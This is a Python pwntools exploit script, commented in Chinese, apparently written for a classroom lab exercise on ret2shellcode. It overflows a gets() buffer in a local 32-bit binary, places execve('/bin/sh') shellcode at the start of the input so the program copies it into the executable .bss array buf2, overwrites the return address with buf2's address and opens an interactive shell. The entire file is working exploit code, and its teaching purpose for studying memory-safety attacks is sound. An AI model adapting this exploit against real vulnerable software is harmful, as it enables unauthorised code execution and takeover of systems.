#!/usr/bin/env python3
# 实验 2A 课堂例题 ret2shellcode 的 exp
#
# 思路：gets(s) 溢出；程序随后自己执行 strncpy(buf2, s, 0x64)，
#       把输入的前 100 字节复制进全局数组 buf2（.bss）。
#       该程序开启了可执行栈（NX 关闭），32 位进程的 .bss 因此可执行。
#       于是把 shellcode 放在输入开头，再覆盖返回地址为 buf2 的地址。
#
# 运行：python exp.py
from pwn import *

context.arch = 'i386'
context.os = 'linux'
context.log_level = 'info'

# .bss 中全局数组 buf2 的地址（nm ret2shellcode | grep buf2）
buf2_addr = 0x0804C040
# 缓冲区 s 首地址到返回地址的距离：s 位于 [ebp-0x64]，再加 4 字节保存的 ebp
offset = 0x64 + 4

shellcode = asm(shellcraft.sh())          # execve("/bin/sh")，不含 \x00 和换行
print('shellcode length: {}'.format(len(shellcode)))
# shellcode 之后的填充只到返回地址为止，保证 shellcode 完整落在 buf2 的前 100 字节内
shellcode_pad = shellcode + (offset - len(shellcode)) * b'A'

sh = process('./ret2shellcode')
sh.recvuntil(b'No system for you this time')
sh.sendline(shellcode_pad + p32(buf2_addr))
sh.interactive()
